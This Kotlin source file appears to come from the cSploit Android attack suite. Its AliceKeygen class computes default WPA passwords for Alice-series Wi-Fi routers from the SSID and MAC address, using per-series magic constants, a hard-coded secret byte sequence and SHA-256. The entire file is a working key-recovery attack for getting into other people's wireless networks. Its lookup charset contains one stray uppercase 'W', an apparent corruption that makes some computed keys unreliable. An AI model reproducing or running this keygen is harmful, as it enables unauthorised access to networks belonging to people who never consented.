/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.wifi.algorithms

import org.csploit.android.wifi.Keygen
import org.csploit.android.wifi.algorithms.helpers.AliceMagicInfo
import java.io.UnsupportedEncodingException
import java.security.MessageDigest
import java.security.NoSuchAlgorithmException

class AliceKeygen(
    ssid: String,
    mac: String,
    level: Int,
    enc: String,
    private val supportedAlice: List<AliceMagicInfo>?
) : Keygen(ssid, mac, level, enc) {

    private var md: MessageDigest? = null
    private val ssidIdentifier: String = ssid.substring(ssid.length - 8)

    override fun getKeys(): MutableList<String>? {
        val supported: List<AliceMagicInfo>? = supportedAlice
        if (supported == null || supported.isEmpty()) {
            setErrorMessage("This Alice series is not yet supported!")
            return null
        }
        try {
            md = MessageDigest.getInstance("SHA-256")
        } catch (e1: NoSuchAlgorithmException) {
            setErrorMessage("This phone cannot process a SHA256 hash.")
            return null
        }
        val serialStrBuilder: StringBuilder = StringBuilder()
        for (j in 0 until supported.size) { /*For pre AGPF 4.5.0sx*/
            serialStrBuilder.append(supported[j].getSerial()).append("X")

            val Q: Int = supported[j].getMagic()!![0]
            val k: Int = supported[j].getMagic()!![1]
            val serial: Int = (Integer.valueOf(ssidIdentifier) - Q) / k
            val tmp: String = Integer.toString(serial)
            for (i in 0 until 7 - tmp.length) {
                serialStrBuilder.append("0")
            }
            serialStrBuilder.append(tmp)

            val mac: ByteArray = ByteArray(6)
            var key: String = ""
            lateinit var hash: ByteArray

            if (getMacAddress().length == 12) {

                for (i in 0 until 12 step 2)
                    mac[i / 2] = ((Character.digit(getMacAddress()[i], 16) shl 4) +
                        Character.digit(getMacAddress()[i + 1], 16)).toByte()

                md!!.reset()
                md!!.update(specialSeq)
                try {
                    md!!.update(serialStrBuilder.toString().toByteArray(charset("ASCII")))
                } catch (e: UnsupportedEncodingException) {
                    e.printStackTrace()
                }
                md!!.update(mac)
                hash = md!!.digest()
                for (i in 0 until 24) {
                    key += preInitCharset[hash[i].toInt() and 0xFF]
                }
                addPassword(key)
            }

            /*For post AGPF 4.5.0sx*/
            var macEth: String = getMacAddress().substring(0, 6)
            var extraNumber: Int = 0
            while (extraNumber <= 9) {
                val calc: String = Integer.toHexString(
                    Integer.valueOf(
                        extraNumber.toString() + ssidIdentifier
                    )
                ).uppercase(java.util.Locale.getDefault())
                if (macEth[5] == calc[0]) {
                    macEth += calc.substring(1)
                    break
                }
                extraNumber++
            }
            if (macEth.equals(getMacAddress().substring(0, 6))) {
                return getResults()
            }
            for (i in 0 until 12 step 2)
                mac[i / 2] = ((Character.digit(macEth[i], 16) shl 4) +
                    Character.digit(macEth[i + 1], 16)).toByte()
            md!!.reset()
            md!!.update(specialSeq)
            try {
                md!!.update(serialStrBuilder.toString().toByteArray(charset("ASCII")))
            } catch (e: UnsupportedEncodingException) {
                e.printStackTrace()
            }
            md!!.update(mac)
            key = ""
            hash = md!!.digest()
            for (i in 0 until 24)
                key += preInitCharset[hash[i].toInt() and 0xFF]
            addPassword(key)
        }
        return getResults()
    }

    companion object {
        private const val preInitCharset: String =
            "0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvWxyz0123"

        private val specialSeq: ByteArray = byteArrayOf(
            0x64, 0xC6.toByte(), 0xDD.toByte(), 0xE3.toByte(),
            0xE5.toByte(), 0x79, 0xB6.toByte(), 0xD9.toByte(),
            0x86.toByte(), 0x96.toByte(), 0x8D.toByte(), 0x34,
            0x45, 0xD2.toByte(), 0x3B, 0x15,
            0xCA.toByte(), 0xAF.toByte(), 0x12, 0x84.toByte(),
            0x02, 0xAC.toByte(), 0x56, 0x00,
            0x05, 0xCE.toByte(), 0x20, 0x75,
            0x91.toByte(), 0x3F, 0xDC.toByte(), 0xE8.toByte()
        )
    }
}
